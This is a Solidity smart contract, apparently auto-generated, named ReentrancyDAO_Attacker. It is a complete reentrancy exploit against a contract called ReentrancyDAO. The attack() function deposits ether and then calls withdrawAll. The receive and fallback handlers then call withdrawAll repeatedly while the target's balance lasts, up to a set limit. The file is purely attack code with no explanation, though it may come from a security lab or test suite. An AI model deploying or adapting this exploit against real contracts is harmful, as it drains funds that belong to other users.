// SPDX-License-Identifier: MIT
// Auto-generated Attacker for ReentrancyDAO
// Pattern: standard
pragma solidity ^0.8.20;

interface IReentrancyDAO {
    function deposit() external payable;
    function withdrawAll() external;
}

contract ReentrancyDAO_Attacker {
    IReentrancyDAO public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IReentrancyDAO(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.deposit{value: amount}();
    }

    function triggerAttack() external {
        target.withdrawAll();
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.deposit{value: msg.value}();
        target.withdrawAll();
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.withdrawAll();
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.withdrawAll();
        }
    }
}
